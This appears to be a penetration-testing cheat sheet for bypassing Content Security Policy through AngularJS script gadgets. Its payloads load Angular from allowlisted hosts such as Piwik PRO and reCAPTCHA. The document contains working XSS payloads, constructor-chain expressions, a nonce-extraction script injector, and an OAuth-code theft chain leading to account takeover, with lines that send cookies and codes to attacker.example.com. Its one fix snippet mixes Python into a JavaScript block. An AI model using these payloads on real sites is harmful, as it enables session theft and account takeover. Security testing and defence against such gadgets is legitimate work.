# AngularJS Script Gadget CSP Bypass

## Overview

AngularJS 1.x HTML attribute directives (`ng-focus`, `ng-click`, `ng-on-error`) exec JS through Angular interpreter — not `eval()` or inline script (both CSP-blocked). Any CSP-allowed source hosting AngularJS → attacker loads bundle, uses directives to exec arbitrary JS, bypasses policy.

---

## Indicators of Vulnerability

- CSP `script-src` allowlist includes: `self`, `*.google.com`, `www.google-analytics.com`, `www.googletagmanager.com`, `ajax.googleapis.com`, `cdn.jsdelivr.net`, `unpkg.com`, `cdnjs.cloudflare.com`, `ps.containers.piwik.pro`, or any AngularJS-hosting domain
- Page HTML contains `ng-app`, `ng-controller`, or `ng-csp`
- Angular template expressions eval: `{{7*7}}` reflected → `49`
- `script-src` has nonce but **omits `strict-dynamic`** — allowlisted CDNs usable for dynamically injected `<script>`
- `<script type="application/json">` blocks contain unsanitized user input
- OAuth error callback params reflected unsanitized

---

## Variant 1: ng-focus + composedPath() + orderBy Gadget

Analytics/tag-manager delivers AngularJS from domain in CSP allowlist.

**Generic ng-focus composedPath gadget:**

```html
<!-- Requires: AngularJS loaded from any CSP-allowed source, ng-app scope active -->
<input
  autofocus
  ng-focus="$event.composedPath()|orderBy:'[].constructor.from([1],alert)'">
```

**Full payload using Piwik PRO:**

```html
<iframe srcdoc="
  <div lang=en ng-app=application ng-csp class=ng-scope>
    <script src=https://ps.containers.piwik.pro/container-debugger/vendor.js></script>
    <script src=https://ps.containers.piwik.pro/container-debugger/scripts.js></script>
    <script src=https://ps.containers.piwik.pro/container-debugger/templates.cache.js></script>
    <input autofocus ng-focus=$event.composedPath()|orderBy:'[].constructor.from([1],alert)'>
  </div>
">
```

**Adapting for other carriers:**

```html
<div ng-app ng-csp>
  <!-- ng-csp tells Angular to work without eval() — required under strict CSP -->
  <script src="https://CSP-ALLOWED-DOMAIN/path/to/angular.min.js"></script>
  <input autofocus ng-focus="$event.composedPath()|orderBy:'[].constructor.from([1],alert)'">
</div>
```

### Example Requests and Responses

```http
GET /page?debug=1&injected=%3Cdiv+ng-app+ng-csp%3E...%3C%2Fdiv%3E HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 200 OK
Content-Security-Policy: script-src 'nonce-abc123' 'self' https://ps.containers.piwik.pro;
Content-Type: text/html

<div ng-app ng-csp>
  <script src="https://ps.containers.piwik.pro/container-debugger/vendor.js"></script>
  <input autofocus ng-focus="$event.composedPath()|orderBy:'[].constructor.from([1],alert)'">
</div>
```

---

## Variant 2: $event.view Pattern (OAuth Callback Reflection)

OAuth callbacks reflect `error_description` unsanitized. If app loads AngularJS from `'self'`:

**$event.view gadget:**

```html
<div ng-app ng-csp>
  <script src="/path/to/angular.js"></script>
  <div ng-click="$event.view.location='https://attacker.example.com/?c='+$event.view.location.hash">
    Click here
  </div>
</div>
```

**Zero-click — stealing OAuth auth code:**

```html
<div ng-app ng-csp>
  <script src="/static/js/angular.min.js"></script>
  <div ng-init="
    code=$event.view.location.search;
    img=new ($event.view.Image)();
    img.src='https://attacker.example.com/steal?q='+code
  ">
  </div>
</div>
```

**Weaponized OAuth callback ATO chain:**

```
1. Craft link initiating OAuth flow on target.example.com
2. Include XSS payload in error_description param
3. Victim clicks: https://target.example.com/oauth/callback?error=access_denied&error_description=<ANGULARJS-XSS-PAYLOAD>
4. Callback reflects payload; Angular bootstraps and fires
5. JS reads OAuth code from window.location, exfils to attacker
6. Attacker exchanges code for token → ATO
```

### Example Requests and Responses

```http
GET /github/oauth/callback?error=access_denied&error_description=PROBE123 HTTP/1.1
Host: target.example.com
```

```http
HTTP/1.1 200 OK
Content-Security-Policy: script-src 'self'; object-src 'none';

<p>Authorization failed: PROBE123</p>
<!-- PROBE123 reflected — confirmed injection -->
```

---

## Variant 3: JSON Script Tag Breakout + AngularJS Expression

`</script>` injection terminates `<script type="application/json">`. Once outside, `{{...}}` evaluated by Angular template engine.

**Script context breakout payload:**

```
"'><script src=x></script>{{constructor.constructor('alert(document.domain)')()}}
```

**AngularJS constructor chain expressions:**

```javascript
{{constructor.constructor('alert(1)')()}}
{{$on.constructor('alert(1)')()}}
{{[].constructor.constructor('alert(1)')()}}
{{constructor.constructor('fetch("https://attacker.example.com/?c="+document.cookie)')()}}
```

**Confirming parsing vuln:**

```bash
# Step 1: Test </script> breaks context
</script><img src=x onerror=alert(1)>

# Step 2: Confirm Angular template evaluation
{{7*7}}

# Step 3: Combine:
"'><script src=x></script>{{constructor.constructor('alert(document.domain)')()}}
```

**Other script types subject to same rule:**

```
<script type="application/json">    ← most common in data APIs
<script type="application/ld+json"> ← structured data / SEO
<script type="text/template">       ← client-side template libraries
<script type="text/ng-template">    ← AngularJS templates
```

**Fix:**

```javascript
import json, re
safe = re.sub(r'</', r'<\\/', json.dumps(user_data))
```

---

## Variant 4: Google-Hosted Scripts as Angular Carriers + Nonce Extraction

Google reCAPTCHA/Analytics bundle AngularJS. Absence of `strict-dynamic` → no nonce needed for allowlisted domains.

**Nonce extraction + script injection:**

```javascript
const nonce = document.querySelector("[nonce]").nonce;
const script = document.createElement("script");
script.src = "https://attacker.example.com/payload.js";
script.nonce = nonce;
document.body.appendChild(script);
```

**ng-on-error gadget (reCAPTCHA carrier):**

```html
<script src='https://www.google.com/recaptcha/about/js/main.min.js'></script>
<img src=x ng-on-error='$event.target.ownerDocument.defaultView.alert(1)'>
```

**Full nonce-extraction + script injection:**

```html
<script src='https://www.google.com/recaptcha/about/js/main.min.js'></script>
<img src=x ng-on-error='
    doc=$event.target.ownerDocument;
    a=doc.defaultView.top.document.querySelector("[nonce]");
    n=a.nonce;
    s=doc.createElement("script");
    s.src="https://attacker.example.com/payload.js";
    s.nonce=n;
    doc.body.appendChild(s)
'>
```

**Common dangerous allowlist entries:**

| Allowlisted Host | Dangerous Gadget |
|---|---|
| `*.google.com` | AngularJS in reCAPTCHA |
| `www.google-analytics.com` | JSONP-like endpoints |
| `www.googletagmanager.com` | Angular bundles |
| `cdn.jsdelivr.net` | Universal CDN — arbitrary gadgets |
| `unpkg.com` | Universal CDN |
| `ajax.googleapis.com` | jQuery JSONP callbacks |
| `cdnjs.cloudflare.com` | Universal CDN |
| `ps.containers.piwik.pro` | AngularJS in analytics debugger |

---

## Validation

```bash
# 1. Inject <b>CANARY</b> — bold renders = HTML injection confirmed
# 2. Confirm AngularJS loads from CSP-allowed source
# 3. Inject {{7*7}} — renders 49 = Angular templates eval
# 4. For script-tag breakout: inject </script><b>BREAKOUT</b> — bold outside script = confirmed
```

```bash
# Stored XSS: use Variant 3 in stored input
"'><script src=x></script>{{constructor.constructor('EXFIL_CODE')()}}

# Reflected XSS: use Variant 1/2 via reflected param
# OAuth Code Theft: Variant 2 on OAuth callback, replace alert(1) with fetch-based exfil
```

**PoC:**

```html
<!-- Variant 1 -->
<div ng-app ng-csp>
  <script src="ANGULAR-FROM-CSP-ALLOWED-HOST"></script>
  <input autofocus ng-focus="$event.composedPath()|orderBy:'[].constructor.from([1],alert)'">
</div>

<!-- Variant 3 -->
{{constructor.constructor('alert(document.domain)')()}}

<!-- Variant 4 -->
<script src='https://www.google.com/recaptcha/about/js/main.min.js'></script>
<img src=x ng-on-error='$event.target.ownerDocument.defaultView.alert(1)'>
```

---

## Key Takeaways

- AngularJS 1.x directives exec through Angular interpreter, not `eval()` — CSP can't block once Angular loaded.
- Any `script-src` allowlist covering AngularJS-serving domain = bypass; includes reCAPTCHA, Analytics, major CDNs.
- Absence of `strict-dynamic` in nonce-based CSP = critical — preserves allowlist bypass even w/ nonces.
- `</script>` parsing escape orthogonal to JSON escaping: `<\/` must be explicitly emitted for user-controlled content in `<script>` regardless of MIME.
- OAuth callback error params (`error_description`) = high-value injection; callback origin holds auth codes → zero-click ATO.
- Nonce values readable via `element.nonce` from JS even when CSS attribute selectors blocked.
